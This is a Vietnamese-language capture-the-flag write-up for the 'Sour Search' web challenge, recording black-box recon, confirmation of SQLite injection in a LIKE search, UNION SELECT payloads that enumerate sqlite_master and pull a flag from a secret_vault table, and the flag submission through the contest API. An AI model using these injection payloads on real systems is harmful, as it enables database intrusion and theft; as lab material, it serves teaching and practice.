# 📝 RECON NOTES: sour_search (WEB) — L3m0nCTF 2026

## 0. Nguồn & truy cập
- Challenge id **129** `Sour Search`, Web, dynamic TRP (500 khởi điểm → 306 lúc mở → nộp được **289**),
  97 solves khi bắt đầu, **by enolaHomes**, channel "The Final Leap" (CH 04).
- Board: `https://play.l3m0nctf.xyz/board/sour-search`
- Instance: `POST /api/v1/l3mon/instances {"challenge_id":129}` → `https://<32hex>.l3m0nctf.xyz/` (TTL ~897s).
- Cookie `__Host-session`, CSRF lấy từ `<meta name="csrf-token">` trên `/board/<slug>`.
- `max_attempts: 0` (không giới hạn) nhưng chỉ nộp **1 lần** vì flag đã khoá được từ trước.

## 1. Bề mặt
```
GET /?q=<name>   → bảng ID | Name | Description | Price
```
- Không file đính kèm, không source (black-box đúng như brief).
- Form GET, render server-side (Jinja), escape đầy đủ ở `value="..."` → **không XSS**.

## 2. Dấu hiệu lỗi (root cause)
| q | phản hồi |
| :-- | :-- |
| `lemon` | 3 dòng khớp |
| `'` | `Error: unrecognized token: "'"` ← **SQLite** |
| `"` | không lỗi, 0 dòng |
| `%` / `_` | trả về **toàn bộ** bảng ⇒ q nằm trong `LIKE '%...%'` |
| `' OR 1=1--` | toàn bộ bảng ⇒ điều kiện nối thẳng vào SQL, không tham số hoá |

⇒ Truy vấn nội bộ:
```sql
SELECT id, name, description, price FROM flavors WHERE name LIKE '%<q>%'
```
⇒ **SQL injection SQLite, thông điệp lỗi được render ra HTML.**

## 3. Xác định cấu trúc
```
%' UNION SELECT 1,2,3,4--        → đúng 4 cột, union row hiển thị đủ
%' UNION SELECT 1,2,3,4,5--      → Error: SELECTs ... same number of result columns
%' UNION SELECT 1,name,3,4 FROM sqlite_master--
   → flavors, secret_vault        ← bảng mục tiêu
```
Schema `secret_vault`: `id INTEGER PRIMARY KEY, label TEXT, value TEXT`.

## 4. Lấy flag (hex để HTML/newline không làm hỏng)
```
%' UNION SELECT id,hex(label),hex(value),4 FROM secret_vault--
  → 1 | flag | L3m0n{82b61e106f2e562457d588fa7a487ef0}
```
Kiểm chứng chéo bằng truy vấn khác (không lặp lại payload cũ):
```
%' UNION SELECT 1,value||'|'||length(value)||'|'||hex(substr(value,1,6))||'|'||hex(substr(value,-1,1)),3,4
   FROM secret_vault WHERE label='flag'--
  → L3m0n{...}|39|4C336D306E7B|7D      (39 ký tự, mở "L3m0n{", đóng "}")
```

## 5. Nộp
```
POST /api/v1/challenges/attempt {"challenge_id":129,"submission":"L3m0n{82b61e106f2e562457d588fa7a487ef0}"}
→ {"status":"correct","value":289,"solves":101}
GET /api/v1/challenges/129 → solved_by_me=true, attempts=1
GET /api/v1/users/me       → score 4113, place 88th
```

## 6. Ghi chú vận hành
- `DELETE /api/v1/l3mon/instances/129` trả 403 "restricted channel" (path cần instance id, POST response
  không trả id) — instance tự hết hạn sau ~15 phút.
- `urllib` mặc định bị **403**; phải dùng `requests` + UA trình duyệt.
- Thứ tự dòng trong UNION không ổn định — luôn chọn theo cột nhận diện (cột 2 bắt đầu `L3m0n{`),
  không lấy "dòng đầu tiên" làm kết quả.
